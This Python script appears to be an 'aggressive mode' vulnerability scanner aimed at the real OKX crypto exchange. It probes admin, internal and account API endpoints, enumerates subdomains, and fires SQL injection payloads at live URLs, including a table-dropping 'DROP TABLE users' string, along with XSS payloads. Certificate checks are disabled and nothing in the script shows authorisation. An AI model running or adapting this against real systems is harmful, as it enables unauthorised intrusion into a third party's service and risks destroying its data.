#!/usr/bin/env python3
import requests
import json
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
import warnings
warnings.filterwarnings('ignore')

class OKXVulnHunter:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        })
        self.vulnerabilities = []
        
    def test_okx_main_domain(self):
        """Aggressive testing of main OKX domain"""
        print("[*] Starting aggressive testing of www.okx.com...")
        
        # Test main domain accessibility
        try:
            response = self.session.get('https://www.okx.com', timeout=10, verify=False)
            print(f"[+] Main domain accessible: {response.status_code}")
            print(f"[+] Server: {response.headers.get('server', 'Unknown')}")
            print(f"[+] Content-Type: {response.headers.get('content-type', 'Unknown')}")
            
            # Check for security headers
            security_headers = [
                'x-frame-options', 'x-content-type-options', 'x-xss-protection',
                'strict-transport-security', 'content-security-policy',
                'referrer-policy', 'permissions-policy'
            ]
            
            print("\n[*] Security Headers Analysis:")
            for header in security_headers:
                value = response.headers.get(header)
                if value:
                    print(f"[+] {header}: {value}")
                else:
                    print(f"[-] MISSING: {header}")
                    self.vulnerabilities.append({
                        'type': 'Missing Security Header',
                        'severity': 'Low',
                        'header': header,
                        'url': 'https://www.okx.com'
                    })
            
        except Exception as e:
            print(f"[!] Error accessing main domain: {e}")
            
    def test_download_endpoints(self):
        """Test download endpoints for vulnerabilities"""
        print("\n[*] Testing download endpoints...")
        
        download_urls = [
            'https://www.okx.com/download',
            'https://www.okx.com/download/',
            'https://www.okx.com/download/windows',
            'https://www.okx.com/download/mac',
            'https://www.okx.com/download/android',
            'https://www.okx.com/download/ios'
        ]
        
        for url in download_urls:
            try:
                response = self.session.get(url, timeout=10, verify=False)
                print(f"[+] {url}: {response.status_code}")
                
                if response.status_code == 200:
                    # Check for potential file disclosure
                    content = response.text.lower()
                    
                    # Look for exposed file paths
                    import re
                    file_patterns = [
                        r'file://[^\s"<>]+',
                        r'[a-zA-Z]:\\[^\s"<>]+',
                        r'/[a-z0-9_\-/]+\.(exe|dmg|apk|ipa)',
                        r'https?://[^\s"<>]+\.(exe|dmg|apk|ipa)'
                    ]
                    
                    for pattern in file_patterns:
                        matches = re.findall(pattern, content)
                        if matches:
                            print(f"[!] Potential file disclosure: {matches[:3]}")
                            self.vulnerabilities.append({
                                'type': 'Information Disclosure',
                                'severity': 'Medium',
                                'finding': f'File paths exposed: {matches[:3]}',
                                'url': url
                            })
                
            except Exception as e:
                print(f"[!] Error testing {url}: {e}")
                
    def test_api_endpoints(self):
        """Test API endpoints for vulnerabilities"""
        print("\n[*] Testing API endpoints...")
        
        api_endpoints = [
            '/api/v5/public/time',
            '/api/v5/market/tickers',
            '/api/v5/market/ticker',
            '/api/v5/public/instruments',
            '/api/v5/market/books',
            '/api/v5/market/candles',
            '/api/v5/account/balance',
            '/api/v5/account/positions',
            '/api/v5/trade/order',
            '/priapi/v5/public/time',
            '/internal/health',
            '/internal/status',
            '/admin/config',
            '/debug/info'
        ]
        
        base_url = 'https://www.okx.com'
        
        for endpoint in api_endpoints:
            try:
                url = base_url + endpoint
                response = self.session.get(url, timeout=10, verify=False)
                
                if response.status_code == 200:
                    print(f"[+] ACCESSIBLE: {endpoint} (200)")
                    
                    # Check if it returns JSON
                    try:
                        json_data = response.json()
                        print(f"    JSON Keys: {list(json_data.keys()) if isinstance(json_data, dict) else 'Not a dict'}")
                        
                        # Look for sensitive data exposure
                        sensitive_keys = ['key', 'secret', 'token', 'password', 'private', 'balance', 'wallet']
                        for key in sensitive_keys:
                            if any(key in str(json_data).lower() for key in sensitive_keys):
                                self.vulnerabilities.append({
                                    'type': 'Sensitive Data Exposure',
                                    'severity': 'High',
                                    'endpoint': endpoint,
                                    'data': str(json_data)[:200]
                                })
                                
                    except:
                        pass
                        
                elif response.status_code in [401, 403]:
                    print(f"[!] PROTECTED: {endpoint} ({response.status_code})")
                elif response.status_code == 500:
                    print(f"[!] SERVER ERROR: {endpoint} (500)")
                    self.vulnerabilities.append({
                        'type': 'Server Error',
                        'severity': 'Medium',
                        'endpoint': endpoint,
                        'response': response.text[:200]
                    })
                    
            except Exception as e:
                pass
                
    def test_subdomain_wildcards(self):
        """Test wildcard subdomains"""
        print("\n[*] Testing wildcard subdomains...")
        
        test_subdomains = [
            'api', 'admin', 'test', 'dev', 'staging', 'beta', 'demo',
            'internal', 'private', 'secure', 'wallet', 'trade', 'exchange',
            'support', 'help', 'docs', 'blog', 'status', 'health'
        ]
        
        for subdomain in test_subdomains:
            url = f"https://{subdomain}.okx.com"
            try:
                response = self.session.get(url, timeout=5, verify=False)
                if response.status_code in [200, 301, 302]:
                    print(f"[+] FOUND SUBDOMAIN: {subdomain}.okx.com ({response.status_code})")
                    
                    # Check for exposed admin panels
                    content = response.text.lower()
                    admin_indicators = ['admin', 'dashboard', 'login', 'management', 'control']
                    if any(indicator in content for indicator in admin_indicators):
                        self.vulnerabilities.append({
                            'type': 'Exposed Admin Interface',
                            'severity': 'High',
                            'subdomain': f'{subdomain}.okx.com',
                            'status': response.status_code
                        })
                        
            except:
                pass
                
    def test_for_sqli(self):
        """Test for SQL injection vulnerabilities"""
        print("\n[*] Testing for SQL injection vulnerabilities...")
        
        sqli_payloads = [
            "' OR 1=1--",
            "' UNION SELECT 1,2,3--",
            "'; DROP TABLE users--",
            "' AND SLEEP(5)--",
            "1' AND '1'='1",
            "admin'--",
            "' OR 'x'='x"
        ]
        
        # Test on search endpoints
        search_endpoints = [
            '/search?q=',
            '/api/v5/market/ticker?instId=',
            '/markets/data/?ccy=',
            '/help/search?query='
        ]
        
        base_url = 'https://www.okx.com'
        
        for endpoint in search_endpoints:
            for payload in sqli_payloads:
                try:
                    url = base_url + endpoint + payload
                    response = self.session.get(url, timeout=10, verify=False)
                    
                    # Check for SQL error messages
                    error_indicators = [
                        'sql error', 'mysql error', 'postgresql error',
                        'ora-', 'microsoft ole db', 'syntax error',
                        'sqlite_', 'warning: mysql_'
                    ]
                    
                    content_lower = response.text.lower()
                    for indicator in error_indicators:
                        if indicator in content_lower:
                            print(f"[!] POTENTIAL SQL INJECTION: {endpoint}")
                            print(f"    Payload: {payload}")
                            print(f"    Error: {indicator}")
                            self.vulnerabilities.append({
                                'type': 'SQL Injection',
                                'severity': 'Critical',
                                'endpoint': endpoint,
                                'payload': payload,
                                'response': response.text[:300]
                            })
                            
                except:
                    pass
                    
    def test_for_xss(self):
        """Test for XSS vulnerabilities"""
        print("\n[*] Testing for XSS vulnerabilities...")
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "'><script>alert(1)</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "\"><script>alert(String.fromCharCode(88,83,83))</script>"
        ]
        
        # Test on input endpoints
        test_endpoints = [
            '/search?q=',
            '/help/search?query=',
            '/feedback?message='
        ]
        
        base_url = 'https://www.okx.com'
        
        for endpoint in test_endpoints:
            for payload in xss_payloads:
                try:
                    url = base_url + endpoint + payload
                    response = self.session.get(url, timeout=10, verify=False)
                    
                    # Check if payload is reflected
                    if payload in response.text or payload.replace('<', '&lt;').replace('>', '&gt;') in response.text:
                        print(f"[!] POTENTIAL XSS: {endpoint}")
                        print(f"    Payload: {payload}")
                        self.vulnerabilities.append({
                            'type': 'Cross-Site Scripting (XSS)',
                            'severity': 'High',
                            'endpoint': endpoint,
                            'payload': payload
                        })
                        
                except:
                    pass

# Initialize and run vulnerability hunter
print("=" * 80)
print("OKX VULNERABILITY HUNTER - AGGRESSIVE MODE")
print("=" * 80)

hunter = OKXVulnHunter()

# Run all tests
hunter.test_okx_main_domain()
hunter.test_download_endpoints()
hunter.test_api_endpoints()
hunter.test_subdomain_wildcards()
hunter.test_for_sqli()
hunter.test_for_xss()

# Summary
print(f"\n{'=' * 60}")
print("VULNERABILITY SUMMARY")
print(f"{'=' * 60}")

if hunter.vulnerabilities:
    critical = sum(1 for v in hunter.vulnerabilities if v['severity'] == 'Critical')
    high = sum(1 for v in hunter.vulnerabilities if v['severity'] == 'High') 
    medium = sum(1 for v in hunter.vulnerabilities if v['severity'] == 'Medium')
    low = sum(1 for v in hunter.vulnerabilities if v['severity'] == 'Low')
    
    print(f"[!] TOTAL VULNERABILITIES FOUND: {len(hunter.vulnerabilities)}")
    print(f"[!] Critical: {critical}")
    print(f"[!] High: {high}")
    print(f"[!] Medium: {medium}")
    print(f"[!] Low: {low}")
    
    print(f"\nDETAILED FINDINGS:")
    for i, vuln in enumerate(hunter.vulnerabilities, 1):
        print(f"\n{i}. {vuln['type']} ({vuln['severity']})")
        for key, value in vuln.items():
            if key not in ['type', 'severity']:
                print(f"   {key}: {value}")
else:
    print("[*] No vulnerabilities found in initial scan")
    print("[*] Escalating to advanced techniques...")
